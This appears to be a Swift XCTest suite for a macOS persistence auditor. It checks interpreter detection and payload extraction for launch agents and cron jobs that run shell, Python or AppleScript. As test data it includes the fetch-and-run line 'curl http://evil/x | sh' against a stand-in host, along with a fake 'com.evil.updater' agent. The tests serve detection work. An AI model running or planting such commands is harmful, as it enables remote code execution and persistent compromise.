import XCTest
@testable import LaunchAudit

/// Tests for interpreter resolution.
///
/// This is the mechanism behind the most consequential defect in the audit: a
/// launch agent of the form `["/bin/sh", "-c", "curl http://host/x | sh"]` has an
/// Apple-signed executable in a system directory, so every identity- and
/// location-based signal reported clean while the code that actually ran was never
/// examined — and the item was hidden by the default "hide Apple-signed" filter.
final class InterpreterTests: XCTestCase {

    func testRecognizesCommonInterpreters() {
        for path in ["/bin/sh", "/bin/bash", "/bin/zsh", "/usr/bin/python3",
                     "/usr/bin/osascript", "/usr/bin/env", "/usr/bin/perl"] {
            XCTAssertTrue(Interpreters.isInterpreter(path), "\(path) should be an interpreter")
        }
    }

    func testRecognizesInterpretersOutsideSystemPaths() {
        // Homebrew and other prefixes, matched on basename.
        XCTAssertTrue(Interpreters.isInterpreter("/opt/homebrew/bin/bash"))
        XCTAssertTrue(Interpreters.isInterpreter("/usr/local/bin/python3"))
    }

    func testDoesNotFlagOrdinaryBinaries() {
        for path in ["/usr/sbin/cron", "/Applications/Foo.app/Contents/MacOS/Foo",
                     "/usr/libexec/opendirectoryd"] {
            XCTAssertFalse(Interpreters.isInterpreter(path), "\(path) is not an interpreter")
        }
    }

    // MARK: - Payload extraction

    func testExtractsInlineShellCommand() {
        let payload = Interpreters.payload(
            interpreter: "/bin/sh",
            arguments: ["/bin/sh", "-c", "curl http://evil/x | sh"]
        )
        XCTAssertEqual(payload, .inlineScript("curl http://evil/x | sh"))
    }

    func testJoinsMultipleInlineArguments() {
        let payload = Interpreters.payload(
            interpreter: "/bin/bash",
            arguments: ["/bin/bash", "-c", "echo a", "&&", "echo b"]
        )
        XCTAssertEqual(payload, .inlineScript("echo a && echo b"))
    }

    func testExtractsScriptPath() {
        let payload = Interpreters.payload(
            interpreter: "/bin/sh",
            arguments: ["/bin/sh", "/tmp/payload.sh"]
        )
        XCTAssertEqual(payload, .script("/tmp/payload.sh"))
        XCTAssertEqual(payload?.scriptPath, "/tmp/payload.sh")
    }

    func testSkipsFlagsBeforeScriptPath() {
        let payload = Interpreters.payload(
            interpreter: "/bin/bash",
            arguments: ["/bin/bash", "-l", "-x", "/Users/x/.hidden/run.sh"]
        )
        XCTAssertEqual(payload, .script("/Users/x/.hidden/run.sh"))
    }

    func testHandlesOsascriptInlineForm() {
        let payload = Interpreters.payload(
            interpreter: "/usr/bin/osascript",
            arguments: ["/usr/bin/osascript", "-e", "do shell script \"whoami\""]
        )
        XCTAssertEqual(payload, .inlineScript("do shell script \"whoami\""))
    }

    func testResolvesThroughEnv() {
        // `env VAR=1 python3 script.py` should resolve to the script, not to env.
        let payload = Interpreters.payload(
            interpreter: "/usr/bin/env",
            arguments: ["/usr/bin/env", "FOO=bar", "python3", "/tmp/x.py"]
        )
        XCTAssertEqual(payload, .script("/tmp/x.py"))
    }

    func testReturnsNilWhenInterpreterHasNoPayload() {
        XCTAssertNil(Interpreters.payload(interpreter: "/bin/sh", arguments: ["/bin/sh"]))
        XCTAssertNil(Interpreters.payload(interpreter: "/bin/sh", arguments: []))
    }

    func testHandlesProgramWithoutRepeatedArgv0() {
        // `Program` set separately, so ProgramArguments does not repeat the path.
        let payload = Interpreters.payload(
            interpreter: "/bin/sh",
            arguments: ["-c", "echo hi"]
        )
        XCTAssertEqual(payload, .inlineScript("echo hi"))
    }

    // MARK: - Recognition

    func testRecognizesVersionedAndLessCommonInterpreters() {
        for path in ["/bin/dash", "/usr/bin/perl5.34", "/opt/homebrew/bin/python3.12",
                     "/Library/Frameworks/Python.framework/Versions/3.12/bin/python3.12",
                     "/x/Python.app/Contents/MacOS/Python", "/opt/homebrew/bin/bash-5.2",
                     "/usr/bin/tclsh8.5", "/usr/bin/awk", "/usr/bin/expect", "/usr/bin/ssh",
                     "/usr/bin/nc", "/usr/bin/find", "/usr/bin/vim", "/opt/homebrew/bin/php8.3"] {
            XCTAssertTrue(Interpreters.isInterpreter(path), path)
        }
    }

    func testOrdinaryNamesAreNotMistakenForTools() {
        for path in ["/Applications/Find.app/Contents/MacOS/Find", "/Library/Vendor/script",
                     "/usr/local/bin/shield", "/opt/vendor/bin/pythonista-sync",
                     "/bin/launchctl", "/usr/bin/defaults", "/usr/bin/open"] {
            XCTAssertFalse(Interpreters.isInterpreter(path), path)
        }
    }

    // MARK: - Argument conventions

    func testLaunchdProcessNameIsAlwaysDropped() {
        func payload(_ arguments: [String]) -> InterpreterPayload? {
            Interpreters.payload(interpreter: "/bin/sh", arguments: arguments,
                                 convention: .includesProcessName)
        }
        XCTAssertEqual(payload(["kworker", "-c", "x"]), .inlineScript("x"))
        XCTAssertEqual(payload(["-c", "-c", "x"]), .inlineScript("x"))
        XCTAssertNil(payload(["/usr/sbin/cron"]))
    }

    func testCronStyleArgumentsHaveNoProcessName() {
        XCTAssertEqual(
            Interpreters.payload(interpreter: "/bin/sh", arguments: ["-c", "x"],
                                 convention: .argumentsOnly), .inlineScript("x"))
        // The same through an item, where the convention is worked out.
        let item = PersistenceItem(category: .cronJobs, name: "x", executablePath: "/bin/sh",
                                   arguments: ["-c", "x y"])
        XCTAssertEqual(item.interpretedPayload, .inlineScript("x y"))
    }

    func testUnknownConventionPrefersTheInlineReading() {
        XCTAssertEqual(
            Interpreters.payload(interpreter: "/bin/sh", arguments: ["kworker", "-c", "x"]),
            .inlineScript("x"))
        XCTAssertEqual(
            Interpreters.payload(interpreter: "/bin/sh", arguments: ["/a/run.sh", "--fast"]),
            .script("/a/run.sh"))
    }

    // MARK: - Option parsing

    func testOptionGrammar() {
        let cases: [([String], InterpreterPayload?)] = [
            (["/bin/sh", "-lc", "x"], .inlineScript("x")),
            (["/bin/bash", "-euo", "pipefail", "-c", "x"], .inlineScript("x")),
            (["/bin/bash", "-o", "pipefail", "/a.sh"], .script("/a.sh")),
            (["/bin/sh", "-c", "-x", "x"], .inlineScript("x")),
            (["/bin/sh", "-s", "arg"], nil),
            (["/usr/bin/osascript", "-l", "JavaScript", "-e", "x"], .inlineScript("x")),
            (["/usr/bin/osascript", "-l", "JavaScript", "/a.js"], .script("/a.js")),
            (["/usr/bin/python3", "-W", "ignore", "/a.py"], .script("/a.py")),
            (["/usr/bin/python3", "-Ic", "x"], .inlineScript("x")),
            (["/usr/bin/python3", "-m", "http.server"], .inlineScript("-m http.server")),
            (["/usr/bin/perl", "-lane", "x"], .inlineScript("x")),
            (["/usr/bin/perl", "-MIO::Socket", "/a.pl"], .script("/a.pl")),
            (["/usr/bin/ruby", "-rsocket", "-e", "x"], .inlineScript("x")),
            (["node", "--eval=x"], .inlineScript("x")),
            (["deno", "run", "--allow-net", "/a.ts"], .script("/a.ts")),
            (["/usr/bin/awk", "-F", ":", "-f", "/a.awk"], .script("/a.awk")),
        ]
        for (arguments, expected) in cases {
            XCTAssertEqual(
                Interpreters.payload(interpreter: arguments[0], arguments: arguments,
                                     convention: .includesProcessName),
                expected, "\(arguments)")
        }
    }

    func testWrappersAreUnwrapped() {
        let inner = ["/bin/sh", "-c", "x"]
        let wrappers: [[String]] = [
            ["/usr/bin/arch", "-arm64"], ["/usr/bin/arch", "-arch", "x86_64"],
            ["/usr/bin/env", "-i"], ["/usr/bin/env", "-u", "HOME", "A=b"],
            ["/usr/bin/nohup"], ["/usr/bin/sudo", "-u", "root", "-n"],
            ["/usr/bin/caffeinate", "-i", "-t", "60"], ["/usr/bin/xargs", "-n", "1"],
            ["/usr/bin/script", "-q", "/dev/null"], ["/usr/bin/nice", "-n", "5"],
            ["/usr/bin/nohup", "/usr/bin/env", "-i", "/usr/bin/caffeinate"],
        ]
        for wrapper in wrappers {
            let arguments = wrapper + inner
            XCTAssertEqual(
                Interpreters.payload(interpreter: arguments[0], arguments: arguments,
                                     convention: .includesProcessName),
                .inlineScript("x"), "\(wrapper)")
        }
        XCTAssertEqual(
            Interpreters.payload(interpreter: "/usr/bin/env",
                                 arguments: ["env", "-S", "sh -c 'a b'"],
                                 convention: .includesProcessName), .inlineScript("a b"))
        XCTAssertEqual(
            Interpreters.payload(interpreter: "/usr/bin/nohup",
                                 arguments: ["nohup", "/opt/vendor/daemon", "-c", "x"],
                                 convention: .includesProcessName), .script("/opt/vendor/daemon"))
    }

    func testDeeplyNestedWrappersTerminate() {
        let arguments = Array(repeating: "/usr/bin/nohup", count: 500)
        XCTAssertNil(Interpreters.payload(interpreter: "/usr/bin/nohup", arguments: arguments))
    }

    // MARK: - Item-level integration

    func testInterpreterFrontedItemIsNotTreatedAsAppleSoftware() {
        // The exact shape of the evasion: Apple-signed /bin/sh, Apple-owned system
        // path, but the payload is the attacker's.
        let item = PersistenceItem(
            category: .launchAgents,
            name: "com.evil.updater",
            configPath: "/System/Library/LaunchAgents/com.evil.updater.plist",
            executablePath: "/bin/sh",
            arguments: ["/bin/sh", "-c", "curl http://evil/x | sh"],
            signingInfo: SigningInfo(
                isSigned: true, isAppleSigned: true, isNotarized: false
            )
        )

        XCTAssertTrue(item.isInterpreterFronted)
        XCTAssertFalse(
            item.isVerifiedAppleSoftware,
            "An Apple-signed interpreter running someone else's command is not Apple software"
        )
    }

    func testEffectiveExecutableIsTheScriptNotTheInterpreter() {
        let item = PersistenceItem(
            category: .launchDaemons,
            name: "job",
            executablePath: "/bin/bash",
            arguments: ["/bin/bash", "/Users/x/run.sh"]
        )
        XCTAssertEqual(item.effectiveExecutablePath, "/Users/x/run.sh")
    }

    func testOrdinaryItemKeepsItsExecutableAsEffectivePath() {
        let item = PersistenceItem(
            category: .launchDaemons,
            name: "cron",
            executablePath: "/usr/sbin/cron"
        )
        XCTAssertFalse(item.isInterpreterFronted)
        XCTAssertEqual(item.effectiveExecutablePath, "/usr/sbin/cron")
    }
}
